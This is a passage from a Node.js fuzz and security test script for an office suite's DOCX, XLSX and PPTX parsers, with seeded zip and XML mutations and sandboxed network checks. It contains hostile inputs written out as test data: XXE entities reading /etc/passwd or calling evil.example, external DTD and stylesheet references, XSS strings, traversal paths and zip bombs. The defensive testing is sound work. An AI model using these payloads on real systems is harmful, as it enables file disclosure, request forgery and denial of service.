#!/usr/bin/env node
// LenaOffice OOXML fuzz/security check (29 Dec 2026, Phase 4):
// structure-aware seeded mutations of .docx/.xlsx/.pptx packages
// against office/richtext-editor.html (docxToHtml), office/sheet.html
// (parseXLSX) and office/slides.html (parsePPTX).
//
// Every case runs in a worker thread with a hard per-case timeout
// (a synchronous regex hang cannot be interrupted by Promise.race,
// so the worker is terminated and respawned). Assertions per case:
//   - completes within its timeout (never hangs);
//   - either throws/rejects with a bounded, non-empty Error message
//     or returns the documented shape with bounded output
//     (error-or-note: specific security cases must error, or succeed
//     only with a note/skip/truncation record);
//   - never touches the network (fetch/XHR/WebSocket/sendBeacon are
//     instrumented in the vm and counted);
//   - no prototype pollution, no javascript:/external image URLs in
//     generated HTML, decompressed sizes stay within declared caps
//     (zip bombs that lie about their uncompressed size must error
//     without inflating the whole payload first).
// Deterministic: mulberry32 PRNG, seed fixed unless FUZZ_SEED set.
// Run: node mobile-apps/scripts/check-ooxml-fuzz.mjs [--quick]
import { readFileSync, writeFileSync, mkdirSync } from "node:fs";
import { dirname, join } from "node:path";
import { fileURLToPath } from "node:url";
import { Worker, isMainThread, parentPort } from "node:worker_threads";
import { deflateRawSync } from "node:zlib";
import vm from "node:vm";

const root = join(dirname(fileURLToPath(import.meta.url)), "../..");
const QUICK = process.argv.includes("--quick");
const SEED = Number(process.env.FUZZ_SEED || 0x1eaf2026) >>> 0;

/* ================= worker: load apps, run one case ================= */
if (!isMainThread) {
  let netCount = 0;
  let unhandled = 0;
  // A parser must never leak an unhandled rejection (it crashes Node
  // and pollutes the browser console); count instead of dying so the
  // case is reported as a failure.
  process.on("unhandledRejection", () => { unhandled++; });
  const netBlock = () => { netCount++; return Promise.reject(new Error("network blocked in fuzz")); };
  function loadApp(file) {
    const html = readFileSync(join(root, `office/${file}.html`), "utf8");
    const script = [...html.matchAll(/<script>([\s\S]*?)<\/script>/g)]
      .map(m => m[1]).sort((a, b) => b.length - a.length)[0];
    const el = () => ({
      style: {}, dataset: {}, innerHTML: "", textContent: "", value: "",
      classList: { add() {}, remove() {}, toggle() {}, contains: () => false },
      addEventListener() {}, querySelectorAll: () => [], querySelector: () => null,
      getAttribute: () => null, setAttribute() {}, appendChild() {}, focus() {},
    });
    const ctx = vm.createContext({
      console, setTimeout, clearTimeout, setInterval, clearInterval,
      TextEncoder, TextDecoder, Blob, Response, CompressionStream,
      DecompressionStream, TransformStream, URL, btoa, atob, alert() {}, prompt: () => null,
      confirm: () => true, FileReader: class {},
      location: { search: "?test" },
      navigator: { sendBeacon: () => { netCount++; return false; } },
      localStorage: { getItem: () => null, setItem() {} },
      fetch: netBlock,
      XMLHttpRequest: class { open() { netCount++; } send() { netCount++; } },
      WebSocket: class { constructor() { netCount++; } },
      document: {
        getElementById: () => el(), querySelectorAll: () => [],
        querySelector: () => null, addEventListener() {},
        createElement: () => el(), body: el(), documentElement: el(),
      },
    });
    ctx.window = ctx; ctx.self = ctx; ctx.addEventListener = () => {};
    try { vm.runInContext(script, ctx); } catch (e) { /* init needs real DOM */ }
    return ctx;
  }
  const parsers = {
    docx: loadApp("richtext-editor").RichTextEditor.docxToHtml,
    xlsx: loadApp("sheet").SheetApp.parseXLSX,
    pptx: loadApp("slides").SlidesApp.parsePPTX,
  };
  parentPort.postMessage({ ready: true });
  parentPort.on("message", async (c) => {
    netCount = 0;
    const unhandledBefore = unhandled;
    const t0 = Date.now();
    const out = { id: c.id, ms: 0, net: 0 };
    try {
      const r = await parsers[c.app](new Uint8Array(c.bytes));
      out.status = "ok";
      if (c.app === "docx") {
        out.shape = typeof r.html === "string" && Array.isArray(r.notes);
        out.outSize = r.html.length;
        out.notes = r.notes.length;
        out.badUrl = /href\s*=\s*"(?:javascript|data|file|vbscript):/i.test(r.html) ||
          /<img[^>]+src\s*=\s*"(?!data:image\/)/i.test(r.html);
        out.sample = r.html.slice(0, 200);
      } else if (c.app === "xlsx") {
        out.shape = Array.isArray(r.sheets) && typeof r.sheetCount === "number";
        out.outSize = r.sheets.reduce((n, s) =>
          n + Object.keys(s.cells || {}).length, 0);
        out.maxCellText = 0;
        for (const s of r.sheets)
          for (const cell of Object.values(s.cells || {}))
            out.maxCellText = Math.max(out.maxCellText,
              String(cell.value ?? "").length);
        out.sheets = r.sheets.length;
        out.notes = (r.truncated ? 1 : 0) +
          ((r.dropped && (r.dropped.charts + r.dropped.condFormats)) || 0) +
          (r.untranslated || 0);
        out.sample = JSON.stringify(r.sheets.map(s => s.name)).slice(0, 200);
      } else {
        out.shape = !!(r.deck && Array.isArray(r.deck.slides) &&
          Array.isArray(r.skipped));
        out.sheets = r.deck.slides.length;
        out.outSize = r.deck.slides.reduce((n, s) =>
          n + (s.elements || []).length, 0);
        out.maxPerSlide = Math.max(0, ...r.deck.slides.map(s =>
          (s.elements || []).length));
        out.notes = r.skipped.length;
        out.sample = JSON.stringify(r.skipped).slice(0, 200);
      }
    } catch (e) {
      out.status = "error";
      out.error = String((e && e.message) || e);
      out.errorIsError = e instanceof Error ||
        (e && e.constructor && e.constructor.name === "Error");
    }
    // let any leaked rejection surface before reporting
    await new Promise(r => setTimeout(r, 0));
    out.ms = Date.now() - t0;
    out.net = netCount;
    out.unhandled = unhandled - unhandledBefore;
    out.polluted = ({}).polluted !== undefined ||
      Object.prototype.polluted !== undefined;
    parentPort.postMessage(out);
  });
} else {

/* ================= main: case generation ================= */
function mulberry32(seed) {
  let a = seed >>> 0;
  return () => {
    a |= 0; a = (a + 0x6D2B79F5) | 0;
    let t = Math.imul(a ^ (a >>> 15), 1 | a);
    t = (t + Math.imul(t ^ (t >>> 7), 61 | t)) ^ t;
    return ((t ^ (t >>> 14)) >>> 0) / 4294967296;
  };
}
const rand = mulberry32(SEED);
const ri = n => Math.floor(rand() * n);
const pick = arr => arr[ri(arr.length)];

const CRC_TABLE = (() => {
  const t = new Uint32Array(256);
  for (let n = 0; n < 256; n++) {
    let c = n;
    for (let k = 0; k < 8; k++) c = (c & 1) ? (0xEDB88320 ^ (c >>> 1)) : (c >>> 1);
    t[n] = c >>> 0;
  }
  return t;
})();
const crc32 = bytes => {
  let c = 0xFFFFFFFF;
  for (const b of bytes) c = CRC_TABLE[(c ^ b) & 0xFF] ^ (c >>> 8);
  return (c ^ 0xFFFFFFFF) >>> 0;
};

/* Zip writer with deliberate-lie knobs for header fuzzing.
   entry: {name, data, method, flags, lieSize, lieCrc, lieCompSize,
           centralName, localName, localExtra, centralExtra,
           lieLocalOffset, version}
   opts: {count, cdOffset, cdSize, comment, prepend, append, disk} */
function zip(entries, opts = {}) {
  const chunks = [], central = [];
  let offset = (opts.prepend || Buffer.alloc(0)).length;
  if (opts.prepend) chunks.push(opts.prepend);
  for (const e of entries) {
    const data = Buffer.isBuffer(e.data) ? e.data : Buffer.from(e.data ?? "");
    const method = e.method ?? 0;
    const comp = e.compData ? Buffer.from(e.compData)
      : method === 8 ? deflateRawSync(data, { level: 9 }) : data;
    const crc = e.lieCrc ?? crc32(data);
    const size = e.lieSize ?? data.length;
    const compSize = e.lieCompSize ?? comp.length;
    const localName = Buffer.from(e.localName ?? e.name);
    const localExtra = e.localExtra || Buffer.alloc(0);
    const local = Buffer.alloc(30);
    local.writeUInt32LE(0x04034b50, 0);
    local.writeUInt16LE(e.version ?? 20, 4);
    local.writeUInt16LE(e.flags ?? 0x0800, 6);
    local.writeUInt16LE(method, 8);
    local.writeUInt32LE(crc, 14);
    local.writeUInt32LE(compSize, 18);
    local.writeUInt32LE(size, 22);
    local.writeUInt16LE(localName.length, 26);
    local.writeUInt16LE(localExtra.length, 28);
    chunks.push(local, localName, localExtra, comp);
    central.push({ e, crc, method, compSize, size, offset });
    offset += 30 + localName.length + localExtra.length + comp.length;
  }
  const cdStart = offset;
  for (const c of central) {
    const name = Buffer.from(c.e.centralName ?? c.e.name);
    const extra = c.e.centralExtra || Buffer.alloc(0);
    const comment = Buffer.from(c.e.entryComment || "");
    const h = Buffer.alloc(46);
    h.writeUInt32LE(0x02014b50, 0);
    h.writeUInt16LE(c.e.version ?? 20, 4);
    h.writeUInt16LE(c.e.version ?? 20, 6);
    h.writeUInt16LE(c.e.flags ?? 0x0800, 8);
    h.writeUInt16LE(c.method, 10);
    h.writeUInt32LE(c.crc, 16);
    h.writeUInt32LE(c.compSize, 20);
    h.writeUInt32LE(c.size, 24);
    h.writeUInt16LE(name.length, 28);
    h.writeUInt16LE(extra.length, 30);
    h.writeUInt16LE(comment.length, 32);
    h.writeUInt16LE(c.e.diskStart ?? 0, 34);
    h.writeUInt32LE(c.e.lieLocalOffset ?? c.offset, 42);
    chunks.push(h, name, extra, comment);
    offset += 46 + name.length + extra.length + comment.length;
  }
  const comment = Buffer.from(opts.comment || "");
  const end = Buffer.alloc(22);
  end.writeUInt32LE(0x06054b50, 0);
  end.writeUInt16LE(opts.disk ?? 0, 4);
  end.writeUInt16LE(opts.cdDisk ?? 0, 6);
  end.writeUInt16LE(opts.count ?? central.length, 8);
  end.writeUInt16LE(opts.count ?? central.length, 10);
  end.writeUInt32LE(opts.cdSize ?? (offset - cdStart), 12);
  end.writeUInt32LE(opts.cdOffset ?? cdStart, 16);
  end.writeUInt16LE(comment.length, 20);
  chunks.push(end, comment);
  if (opts.append) chunks.push(opts.append);
  return Buffer.concat(chunks);
}
const zip64Extra = (size, compSize, offset) => {
  const b = Buffer.alloc(4 + 24);
  b.writeUInt16LE(0x0001, 0); b.writeUInt16LE(24, 2);
  b.writeBigUInt64LE(BigInt(size), 4);
  b.writeBigUInt64LE(BigInt(compSize), 12);
  b.writeBigUInt64LE(BigInt(offset), 20);
  return b;
};

/* ---- minimal valid base packages ---- */
const REL = "http://schemas.openxmlformats.org/officeDocument/2006/relationships/";
const docxParts = () => ([
  { name: "[Content_Types].xml", data: `<?xml version="1.0"?><Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"><Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/><Default Extension="xml" ContentType="application/xml"/><Override PartName="/word/document.xml" ContentType="application/vnd.openxmlformats-officedocument.wordprocessingml.document.main+xml"/></Types>` },
  { name: "_rels/.rels", data: `<?xml version="1.0"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="${REL}officeDocument" Target="word/document.xml"/></Relationships>` },
  { name: "word/document.xml", data: `<?xml version="1.0" encoding="UTF-8"?><w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main" xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships"><w:body><w:p><w:r><w:t>Hello fuzz</w:t></w:r></w:p><w:p><w:hyperlink r:id="rId5"><w:r><w:t>link</w:t></w:r></w:hyperlink></w:p></w:body></w:document>` },
  { name: "word/_rels/document.xml.rels", data: `<?xml version="1.0"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId5" Type="${REL}hyperlink" Target="https://example.com/" TargetMode="External"/></Relationships>` },
]);
const xlsxParts = () => ([
  { name: "[Content_Types].xml", data: `<?xml version="1.0"?><Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"><Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/><Default Extension="xml" ContentType="application/xml"/><Override PartName="/xl/workbook.xml" ContentType="application/vnd.openxmlformats-officedocument.spreadsheetml.sheet.main+xml"/></Types>` },
  { name: "_rels/.rels", data: `<?xml version="1.0"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="${REL}officeDocument" Target="xl/workbook.xml"/></Relationships>` },
  { name: "xl/workbook.xml", data: `<?xml version="1.0"?><workbook xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main" xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships"><sheets><sheet name="Sheet1" sheetId="1" r:id="rId1"/></sheets></workbook>` },
  { name: "xl/_rels/workbook.xml.rels", data: `<?xml version="1.0"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="${REL}worksheet" Target="worksheets/sheet1.xml"/><Relationship Id="rId2" Type="${REL}sharedStrings" Target="sharedStrings.xml"/><Relationship Id="rId3" Type="${REL}styles" Target="styles.xml"/></Relationships>` },
  { name: "xl/worksheets/sheet1.xml", data: `<?xml version="1.0"?><worksheet xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main"><sheetData><row r="1"><c r="A1" t="s"><v>0</v></c><c r="B1"><v>42</v></c></row></sheetData></worksheet>` },
  { name: "xl/sharedStrings.xml", data: `<?xml version="1.0"?><sst xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main" count="1" uniqueCount="1"><si><t>Hello fuzz</t></si></sst>` },
  { name: "xl/styles.xml", data: `<?xml version="1.0"?><styleSheet xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main"><fonts count="1"><font><sz val="11"/><name val="Calibri"/></font></fonts><fills count="2"><fill><patternFill patternType="none"/></fill><fill><patternFill patternType="gray125"/></fill></fills><cellXfs count="1"><xf numFmtId="0" fontId="0" fillId="0"/></cellXfs></styleSheet>` },
]);
const pptxParts = () => ([
  { name: "[Content_Types].xml", data: `<?xml version="1.0"?><Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"><Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/><Default Extension="xml" ContentType="application/xml"/><Override PartName="/ppt/presentation.xml" ContentType="application/vnd.openxmlformats-officedocument.presentationml.presentation.main+xml"/><Override PartName="/ppt/slides/slide1.xml" ContentType="application/vnd.openxmlformats-officedocument.presentationml.slide+xml"/></Types>` },
  { name: "_rels/.rels", data: `<?xml version="1.0"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="${REL}officeDocument" Target="ppt/presentation.xml"/></Relationships>` },
  { name: "ppt/presentation.xml", data: `<?xml version="1.0"?><p:presentation xmlns:p="http://schemas.openxmlformats.org/presentationml/2006/main" xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships"><p:sldSz cx="9144000" cy="5143500"/><p:sldIdLst><p:sldId id="256" r:id="rId2"/></p:sldIdLst></p:presentation>` },
  { name: "ppt/_rels/presentation.xml.rels", data: `<?xml version="1.0"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId2" Type="${REL}slide" Target="slides/slide1.xml"/></Relationships>` },
  { name: "ppt/slides/slide1.xml", data: `<?xml version="1.0"?><p:sld xmlns:p="http://schemas.openxmlformats.org/presentationml/2006/main" xmlns:a="http://schemas.openxmlformats.org/drawingml/2006/main" xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships"><p:cSld><p:spTree><p:sp><p:nvSpPr><p:cNvPr id="2" name="Title"/><p:cNvSpPr/><p:nvPr/></p:nvSpPr><p:spPr><a:xfrm><a:off x="0" y="0"/><a:ext cx="9144000" cy="1000000"/></a:xfrm><a:prstGeom prst="rect"/></p:spPr><p:txBody><a:p><a:r><a:t>Hello fuzz</a:t></a:r></a:p></p:txBody></p:sp></p:spTree></p:cSld></p:sld>` },
  { name: "ppt/slides/_rels/slide1.xml.rels", data: `<?xml version="1.0"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"></Relationships>` },
]);
const BASES = {
  docx: { parts: docxParts, main: "word/document.xml",
          rels: "word/_rels/document.xml.rels", secondary: "[Content_Types].xml" },
  xlsx: { parts: xlsxParts, main: "xl/worksheets/sheet1.xml",
          rels: "xl/_rels/workbook.xml.rels", secondary: "xl/sharedStrings.xml",
          workbook: "xl/workbook.xml", styles: "xl/styles.xml" },
  pptx: { parts: pptxParts, main: "ppt/slides/slide1.xml",
          rels: "ppt/_rels/presentation.xml.rels",
          secondary: "ppt/presentation.xml" },
};
const withPart = (app, name, data, extra = {}) =>
  BASES[app].parts().map(p => p.name === name ? { ...p, data, ...extra } : p);
const addPart = (app, entry) => [...BASES[app].parts(), entry];
const dropPart = (app, name) => BASES[app].parts().filter(p => p.name !== name);

/* ---- case list ---- */
const cases = [];
let seq = 0;
function add(app, family, bytes, expect = "either", opts = {}) {
  cases.push({ id: `${app}/${family}/${seq++}`, app, family,
    bytes: Buffer.isBuffer(bytes) ? bytes : Buffer.from(bytes),
    expect, timeout: opts.timeout || 4000, maxMs: opts.maxMs || 0,
    note: !!opts.note, maxOut: opts.maxOut || 0,
    forbid: opts.forbid || null });
}
const S = QUICK ? 0.25 : 1;
const N = n => Math.max(2, Math.round(n * S));

const XML_ATTACKS = [
  ["xxe-file", `<?xml version="1.0"?><!DOCTYPE r [<!ENTITY x SYSTEM "file:///etc/passwd">]><r>&x;</r>`],
  ["xxe-http", `<?xml version="1.0"?><!DOCTYPE r [<!ENTITY x SYSTEM "https://evil.example/x">]><r>&x;</r>`],
  ["xxe-param", `<?xml version="1.0"?><!DOCTYPE r [<!ENTITY % p SYSTEM "file:///etc/passwd"> %p;]><r>hi</r>`],
  ["entity-expand", `<?xml version="1.0"?><!DOCTYPE r [<!ENTITY a "0123456789"><!ENTITY b "&a;&a;&a;&a;&a;&a;&a;&a;&a;&a;"><!ENTITY c "&b;&b;&b;&b;&b;&b;&b;&b;&b;&b;"><!ENTITY d "&c;&c;&c;&c;&c;&c;&c;&c;&c;&c;">]><r>&d;&d;&d;</r>`],
  ["doctype-public", `<?xml version="1.0"?><!DOCTYPE r PUBLIC "-//X//DTD//EN" "https://evil.example/x.dtd"><r>hi</r>`],
  ["doctype-system", `<?xml version="1.0"?><!DOCTYPE r SYSTEM "https://evil.example/x.dtd"><r>hi</r>`],
  ["doctype-plain", `<?xml version="1.0"?><!DOCTYPE r><r>hi</r>`],
  ["doctype-lower", `<?xml version="1.0"?><!doctype r [<!entity x "y">]><r>&x;</r>`],
  ["doctype-spaces", `<?xml version="1.0"?><!DOCTYPE  r  [  <!ENTITY  x  "y" > ]><r>&x;</r>`],
  ["cdata-unclosed", `<r><![CDATA[` + "x".repeat(5000)],
  ["cdata-nested", `<r><![CDATA[<![CDATA[evil]]>]]></r>`],
  ["comment-unclosed", `<r><!--` + "x".repeat(5000)],
  ["pi-unclosed", `<r><?php evil` + "x".repeat(2000)],
  ["pi-xml-stylesheet", `<?xml-stylesheet type="text/xsl" href="https://evil.example/x.xsl"?><r>hi</r>`],
  ["numeric-entities", `<r>&#x110000;&#999999999;&#xD800;&#0;&#xZZ;&#;</r>`],
  ["entity-soup", `<r>` + "&amp;".repeat(2000) + "&unknown;".repeat(500) + `</r>`],
  ["null-bytes", Buffer.from("<r>hi\x00\x01\x02there</r>", "latin1")],
  ["invalid-utf8", Buffer.concat([Buffer.from("<r>"), Buffer.from([0xff, 0xfe, 0xc0, 0xaf, 0xed, 0xa0, 0x80, 0xf4, 0x90, 0x80, 0x80]), Buffer.from("</r>")])],
  ["utf16le-lie", Buffer.from(`<?xml version="1.0" encoding="UTF-8"?><r>hi</r>`, "utf16le")],
  ["utf16be-lie", Buffer.from(`<?xml version="1.0" encoding="UTF-8"?><r>hi</r>`, "utf16le").swap16()],
  ["utf16-bom", Buffer.concat([Buffer.from([0xff, 0xfe]), Buffer.from(`<r>hi</r>`, "utf16le")])],
  ["encoding-lie-16", `<?xml version="1.0" encoding="UTF-16"?><r>hi</r>`],
  ["encoding-lie-ebcdic", `<?xml version="1.0" encoding="IBM037"?><r>hi</r>`],
  ["bom-mid", "\ufeff\ufeff<r>\ufeffhi</r>"],
  ["huge-attr", `<r a="${"x".repeat(200000)}">hi</r>`],
  ["many-attrs", `<r ${Array.from({ length: 5000 }, (_, i) => `a${i}="v"`).join(" ")}>hi</r>`],
  ["attr-entity", `<r a="&xxe;&#x110000;&quot;evil">hi</r>`],
  ["attr-unclosed-quote", `<r a="unterminated>` + "x".repeat(5000)],
  ["deep-balanced", "<r>" + "<a>".repeat(2000) + "x" + "</a>".repeat(2000) + "</r>"],
  ["deep-unclosed", "<r>" + "<a>".repeat(20000)],
  ["mismatched-closes", "<r>" + "<a>".repeat(20000) + "</b>".repeat(20000) + "</r>"],
  ["close-only", "</r>".repeat(5000)],
  ["huge-text", `<r>${"x".repeat(500000)}</r>`],
  ["script-tag", `<r><script>alert(1)</script><img src=x onerror=alert(1)></r>`],
  ["proto-attrs", `<r __proto__="polluted" constructor="polluted">hi</r>`],
];
const EXTERNAL_TARGETS = [
  "https://evil.example/x", "http://evil.example/x", "file:///etc/passwd",
  "file://evil.example/share", "\\\\evil.example\\share", "//evil.example/x",
  "javascript:alert(1)", "data:text/html,<script>alert(1)</script>",
  "vbscript:msgbox", "ftp://evil.example/x", "../outside.xml",
  "../../etc/passwd", "/etc/passwd", "word/../../secret.xml",
  "%2e%2e/%2e%2e/etc/passwd", "..%2f..%2fetc/passwd", "C:\\Windows\\win.ini",
];

for (const app of ["docx", "xlsx", "pptx"]) {
  const base = BASES[app];
  const baseZip = zip(base.parts());
  add(app, "base-valid", baseZip, "ok");
  add(app, "base-deflated", zip(base.parts().map(p => ({ ...p, method: 8 }))), "ok");
  add(app, "empty-input", Buffer.alloc(0), "error");
  add(app, "tiny-input", Buffer.from([0x50, 0x4b]), "error");

  // truncations of the whole zip at seeded offsets
  for (let i = 0; i < N(100); i++)
    add(app, "trunc-zip", baseZip.subarray(0, ri(baseZip.length)));
  for (const cut of [1, 21, 22, 23, baseZip.length - 22, baseZip.length - 1])
    add(app, "trunc-zip-edge", baseZip.subarray(0, Math.max(0, cut)), "error");
  // seeded byte flips in the zip container
  for (let i = 0; i < N(250); i++) {
    const b = Buffer.from(baseZip);
    for (let f = 0, n = 1 + ri(8); f < n; f++) b[ri(b.length)] = ri(256);
    add(app, "flip-zip", b);
  }
  // part truncations / corruption
  for (const p of base.parts())
    for (const frac of [0, 0.1, 0.5, 0.9, 0.99])
      add(app, "trunc-part", zip(withPart(app, p.name,
        String(p.data).slice(0, Math.floor(String(p.data).length * frac)))));
  for (let i = 0; i < N(150); i++) {
    const p = pick(base.parts());
    const b = Buffer.from(String(p.data));
    for (let f = 0, n = 1 + ri(12); f < n && b.length; f++) b[ri(b.length)] = ri(256);
    add(app, "corrupt-part", zip(withPart(app, p.name, b)));
  }
  // missing parts
  for (const p of base.parts())
    add(app, "missing-part", zip(dropPart(app, p.name)));
  // duplicate parts (parser-differential risk: must reject)
  for (const p of base.parts()) {
    add(app, "dup-part", zip([...base.parts(), { name: p.name, data: "<r>second</r>" }]), "error");
    add(app, "dup-part-first-evil", zip([{ name: p.name, data: "<r>first</r>" }, ...base.parts()]), "error");
  }
  // zip header lies
  const lies = [
    e => ({ ...e, lieSize: 0 }), e => ({ ...e, lieSize: 1 }),
    e => ({ ...e, lieSize: 0xFFFFFFF0 }), e => ({ ...e, lieCrc: 0 }),
    e => ({ ...e, lieCrc: 0xDEADBEEF }), e => ({ ...e, lieCompSize: 0 }),
    e => ({ ...e, lieCompSize: 0xFFFFFFF0 }),
    e => ({ ...e, flags: 0x0801 }),               // encrypted bit
    e => ({ ...e, flags: 0x0808 }),               // data descriptor
    e => ({ ...e, method: 12 }),                  // bzip2
    e => ({ ...e, method: 99 }),                  // AES
    e => ({ ...e, method: 8, compData: Buffer.from("not deflate at all") }),
    e => ({ ...e, lieLocalOffset: 0 }),
    e => ({ ...e, lieLocalOffset: 0xFFFFFFF0 }),
    e => ({ ...e, localName: "different/name.xml" }),
    e => ({ ...e, centralName: "../traversal.xml" }),
    e => ({ ...e, centralName: "/absolute.xml" }),
    e => ({ ...e, centralName: "back\\slash.xml" }),
    e => ({ ...e, centralName: "__proto__" }),
    e => ({ ...e, centralName: "x".repeat(5000) }),
    e => ({ ...e, diskStart: 1 }),
    e => ({ ...e, version: 63 }),
    e => ({ ...e, entryComment: "c".repeat(1000) }),
    e => ({ ...e, localExtra: zip64Extra(10, 10, 0) }),
    e => ({ ...e, centralExtra: zip64Extra(10, 10, 0) }),
  ];
  for (let i = 0; i < N(150); i++) {
    const parts = base.parts();
    const idx = ri(parts.length);
    parts[idx] = pick(lies)(parts[idx]);
    add(app, "zip-header-lie", zip(parts));
  }
  // EOCD lies / zip64 markers / prepended+appended junk
  add(app, "eocd-count-lie", zip(base.parts(), { count: 0xFFFF }), "error");
  add(app, "eocd-count-small", zip(base.parts(), { count: 1 }));
  add(app, "eocd-count-big", zip(base.parts(), { count: 60000 }), "error");
  add(app, "eocd-cd-offset-lie", zip(base.parts(), { cdOffset: 0xFFFFFFFF }), "error");
  add(app, "eocd-cd-offset-zero", zip(base.parts(), { cdOffset: 0 }), "error");
  add(app, "eocd-cd-size-lie", zip(base.parts(), { cdSize: 0xFFFFFFFF }));
  add(app, "eocd-disk-lie", zip(base.parts(), { disk: 1, cdDisk: 1 }));
  add(app, "eocd-comment", zip(base.parts(), { comment: "x".repeat(60000) }));
  add(app, "prepend-junk", zip(base.parts(), { prepend: Buffer.from("MZ" + "x".repeat(500)) }));
  add(app, "append-junk", zip(base.parts(), { append: Buffer.from("trailing junk") }));
  add(app, "append-fake-eocd", Buffer.concat([baseZip,
    Buffer.from([0x50, 0x4b, 0x05, 0x06, ...new Array(18).fill(0)])]));
  const zip64Part = base.parts().map((p, i) => i === 0
    ? { ...p, lieSize: 0xFFFFFFFF, centralExtra: zip64Extra(100, 100, 0) } : p);
  add(app, "zip64-size", zip(zip64Part), "error");
  add(app, "zip64-offset", zip(base.parts().map((p, i) => i === 0
    ? { ...p, lieLocalOffset: 0xFFFFFFFF } : p)), "error");

  // zip bombs: honest declared size over cap (lie in header, tiny data),
  // lying small declared size with large actual inflation, nested zips,
  // many entries, high-ratio honest payload under cap.
  add(app, "bomb-declared-huge", zip(withPart(app, base.main, "x",
    { lieSize: 500 * 1024 * 1024 })), "error");
  for (const mb of [4, 16]) {
    const big = Buffer.alloc(mb * 1024 * 1024, 0x61);
    add(app, `bomb-lie-small-${mb}mb`, zip(withPart(app, base.main, big,
      { method: 8, lieSize: 1000 })), "error", { timeout: 10000, maxMs: 4000 });
  }
  add(app, "bomb-nested-part", zip(addPart(app,
    { name: "word/embeddings/nested.zip", data: baseZip, method: 8 })));
  add(app, "bomb-nested-main", zip(withPart(app, base.main, baseZip)));
  add(app, "bomb-self-ref-part", zip(addPart(app,
    { name: "customXml/item1.xml", data: zip(addPart(app,
      { name: "customXml/item1.xml", data: baseZip })) })));
  const many = [...base.parts()];
  for (let i = 0; i < 6000; i++)
    many.push({ name: `word/media/f${i}.bin`, data: Buffer.alloc(64, 65), method: 8 });
  add(app, "many-entries", zip(many), app === "docx" ? "error" : "either",
    { timeout: 10000 });
  const dupMany = [...base.parts()];
  for (let i = 0; i < 3000; i++)
    dupMany.push({ name: "word/media/same.bin", data: "x" });
  add(app, "many-dup-entries", zip(dupMany), "error", { timeout: 10000 });

  // XML attacks in main / rels / secondary parts
  for (const [name, payload] of XML_ATTACKS) {
    const isEntity = /ENTITY|DOCTYPE[^>]*SYSTEM|DOCTYPE[^>]*PUBLIC/i.test(
      Buffer.isBuffer(payload) ? "" : payload);
    add(app, `xml-${name}-main`, zip(withPart(app, base.main, payload)),
      isEntity ? "error" : "either",
      { timeout: 5000, forbid: "root:" });
    add(app, `xml-${name}-rels`, zip(withPart(app, base.rels, payload)),
      "either", { timeout: 5000, forbid: "root:" });
  }
  // external / traversal relationship targets
  for (const target of EXTERNAL_TARGETS) {
    const relsXml = `<?xml version="1.0"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="${REL}worksheet" Target="${target.replace(/&/g, "&amp;").replace(/"/g, "&quot;")}"/><Relationship Id="rId2" Type="${REL}slide" Target="${target.replace(/&/g, "&amp;").replace(/"/g, "&quot;")}"/><Relationship Id="rId5" Type="${REL}hyperlink" Target="${target.replace(/&/g, "&amp;").replace(/"/g, "&quot;")}" TargetMode="External"/><Relationship Id="rId6" Type="${REL}image" Target="${target.replace(/&/g, "&amp;").replace(/"/g, "&quot;")}" TargetMode="External"/></Relationships>`;
    add(app, "external-rel", zip(withPart(app, base.rels, relsXml)));
  }
  // macro / OLE / ActiveX / external-link parts must be inert
  for (const name of ["word/vbaProject.bin", "xl/vbaProject.bin",
      "ppt/vbaProject.bin", "word/embeddings/oleObject1.bin",
      "xl/embeddings/oleObject1.bin", "ppt/embeddings/oleObject1.bin",
      "word/activeX/activeX1.xml", "xl/externalLinks/externalLink1.xml",
      "word/altChunk.mht", "customXml/item1.xml"]) {
    add(app, "macro-ole-part", zip(addPart(app,
      { name, data: Buffer.from("MZ\x90\x00macro-payload-marker") })),
      "either", { forbid: "macro-payload-marker" });
  }
  add(app, "macro-content-type", zip(withPart(app, "[Content_Types].xml",
    `<?xml version="1.0"?><Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"><Override PartName="/word/document.xml" ContentType="application/vnd.ms-word.document.macroEnabled.main+xml"/><Override PartName="/xl/workbook.xml" ContentType="application/vnd.ms-excel.sheet.macroEnabled.main+xml"/><Override PartName="/ppt/presentation.xml" ContentType="application/vnd.ms-powerpoint.presentation.macroEnabled.main+xml"/></Types>`)));
  // traversal / proto part names added alongside a valid package
  for (const name of ["../evil.xml", "/evil.xml", "word/../../evil.xml",
      "__proto__", "constructor", "word/media/../../evil.png",
      "a".repeat(3000) + ".xml"])
    add(app, "evil-part-name", zip(addPart(app, { name, data: "<r>x</r>" })));
  // random XML token soup in the main part
  const tokens = ["<w:p>", "</w:p>", "<w:r>", "</w:r>", "<w:t>", "</w:t>",
    "<c>", "</c>", "<v>", "</v>", "<a:t>", "</a:t>", "<p:sp>", "</p:sp>",
    "<si>", "</si>", "<t>", "</t>", "text", "&amp;", "&xxe;", "<!--", "-->",
    "<![CDATA[", "]]>", "<?pi?>", "<r a=\"v\">", "</r>", "<", ">", "\"",
